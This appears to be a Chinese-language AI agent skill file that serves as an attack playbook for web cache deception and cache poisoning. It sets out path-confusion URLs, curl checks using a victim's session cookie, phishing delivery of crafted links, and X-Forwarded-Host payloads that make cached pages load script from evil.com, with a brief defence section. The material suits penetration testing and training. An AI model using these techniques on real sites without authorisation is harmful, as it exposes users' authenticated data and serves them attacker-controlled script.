---
name: web-cache-deception
description: >-
  Web 缓存欺骗与缓存投毒打法手册。适用于 CDN、反向代理或应用缓存
  可能因路径混淆或缓存键操纵而将敏感认证内容提供给其他用户的场景。
---

# SKILL: Web 缓存欺骗 — 专家攻击手册

> **AI LOAD INSTRUCTION**：Web 缓存欺骗与缓存投毒技术。涵盖路径混淆攻击、CDN 缓存行为利用、缓存键操纵，以及缓存欺骗（窃取数据）与缓存投毒（提供恶意内容）之间的区别。由 Omer Gil 在 Black Hat 2017 上提出，此后得到大幅扩展。

### 高级参考

当你需要以下内容时，也请加载 [CACHE_POISONING_TECHNIQUES.md](./CACHE_POISONING_TECHNIQUES.md)：
- Web 缓存投毒 vs Web 缓存欺骗 — 明确区分与攻击流程对比
- 未键控头部投毒（X-Forwarded-Host、X-Forwarded-Scheme、X-Original-URL、多个 Host 头部）
- 未键控参数投毒（utm_content、fbclid、callback，被回显但不在缓存键中）
- Fat GET 缓存投毒（body 参数被回显但未被键控）
- 通过分号与重复参数解析差异实现的参数隐藏（parameter cloaking）
- CDN 特定行为：Cloudflare、CloudFront、Akamai、Varnish、Fastly（缓存键组成、调试头部、ESI）
- Vary 头部操纵、缓存分区攻击以及缺失 Vary 的漏洞

## 1. 核心概念

### Web 缓存欺骗（窃取认证数据）

攻击者诱导受害者在一个缓存视为静态资源的 URL 上请求其认证页面：

```
Victim visits: https://target.com/account/profile/nonexistent.css
→ Application ignores "nonexistent.css", serves /account/profile (with auth data)
→ CDN sees .css extension → caches the response
→ Attacker fetches: https://target.com/account/profile/nonexistent.css
→ CDN serves cached authenticated content → attacker reads victim's data
```

### Web 缓存投毒（提供恶意内容）

攻击者操纵未键控的请求组件（头部、Cookie），使缓存存储恶意响应：

```
GET /page HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com
→ Application generates: <script src="https://evil.com/js/app.js">
→ Cache stores this response
→ Normal users hit cache → load attacker's JavaScript
```

---

## 2. 缓存欺骗 — 攻击方法论

### 步骤 1：识别可缓存的路径模式

CDN 通常按文件扩展名缓存：
```text
.css  .js  .jpg  .png  .gif  .svg  .ico
.woff .woff2  .ttf  .pdf  .json (sometimes)
```

### 步骤 2：测试路径混淆

```text
# Append static extension to authenticated endpoint:
https://target.com/api/me/info.css
https://target.com/account/profile/x.js
https://target.com/settings/avatar.png
https://target.com/dashboard/data.json

# Path traversal style:
https://target.com/account/profile/..%2fstatic/app.css
```

### 步骤 3：验证缓存

```bash
# Request as victim (authenticated):
curl -H "Cookie: session=VICTIM" https://target.com/account/profile/x.css

# Check response headers:
# X-Cache: MISS (first request)
# Age: 0

# Request again as attacker (no auth):
curl https://target.com/account/profile/x.css

# Check response:
# X-Cache: HIT
# Contains victim's authenticated content? → vulnerable
```

### 步骤 4：投递给受害者

通过钓鱼、消息或嵌入将构造好的 URL 发送给受害者：
```
https://target.com/account/profile/tracking.gif
```

---

## 3. 缓存投毒 — 攻击方法论

### 发现未键控输入

缓存键通常包括：`Host`、URL 路径、查询字符串。
通常 **不在** 缓存键中的有：`X-Forwarded-Host`、`X-Forwarded-Scheme`、`X-Original-URL`、Cookie、自定义头部。

```bash
# Test if X-Forwarded-Host is reflected but not keyed:
curl -H "X-Forwarded-Host: evil.com" https://target.com/page
# If response contains evil.com and caches → poisonable
```

### 常见未键控头部

```text
X-Forwarded-Host      X-Forwarded-Scheme    X-Forwarded-Proto
X-Original-URL        X-Rewrite-URL         X-Host
X-Forwarded-Server    Forwarded             True-Client-IP
```

### 通过 Host 头部进行缓存投毒

```
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

→ Response: <link href="//evil.com/static/main.css">
→ Cached → all users load attacker's CSS/JS
```

---

## 4. 路径规范化差异

缓存欺骗的关键：**CDN 与应用对路径的规范化方式不同**。

| 组件 | 行为 |
|---|---|
| CDN（Cloudflare、Akamai） | 基于完整 URL 路径（含扩展名）缓存 |
| 应用（Rails、Django、Express） | 可能忽略尾部路径段或扩展名 |
| 反向代理（Nginx） | 可能在转发前剥离或重写路径 |

```text
# Application treats these as equivalent:
/account/profile
/account/profile/anything
/account/profile/x.css
/account/profile;.css

# CDN treats .css as cacheable static asset
→ Mismatch = vulnerability
```

---

## 5. 缓存投毒真实世界模式

### X-Forwarded-Host → Open Graph / Meta 标签注入

```text
# Target page uses X-Forwarded-Host to generate meta tags:
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

# Response:
<meta property="og:image" content="https://evil.com/assets/logo.png">
# or:
<link rel="canonical" href="https://evil.com/">

# If response is cached → all users see evil.com references
# Impact: XSS via injected JS path, phishing via canonical redirect, SEO hijack
```

### 利用路径分隔符技巧的缓存欺骗

```text
# Semicolon (treated as path parameter by some frameworks):
/account/profile;.css

# Encoded separators:
/account/profile%2F.css

# Trailing dot/space:
/account/profile/.css
/account/profile .css
```

---

## 6. 防御

### 针对缓存欺骗

- 仅缓存显式声明的静态路径（例如 `/static/*`、`/assets/*`）
- 绝不单纯基于文件扩展名缓存
- 在认证端点上设置 `Cache-Control: no-store, private`
- 使用 `Vary: Cookie` 防止跨用户缓存命中

### 针对缓存投毒

- 将所有被回显的头部纳入缓存键
- 校验并清理 `X-Forwarded-*` 头部
- 对动态内容使用 `Cache-Control: no-cache`
- 在 CDN 边缘剥离未知头部

---

## 6. 测试检查清单

```
□ Identify CDN/cache layer (X-Cache, Age, Via headers)
□ Append .css/.js/.png to authenticated API endpoints
□ Check if response is cached (X-Cache: HIT on second request)
□ Test path separators: /x.css, ;.css, %2F.css
□ Test unkeyed headers: X-Forwarded-Host, X-Original-URL
□ Verify Cache-Control headers on sensitive endpoints
□ Check Vary header presence
□ Test with and without authentication
```
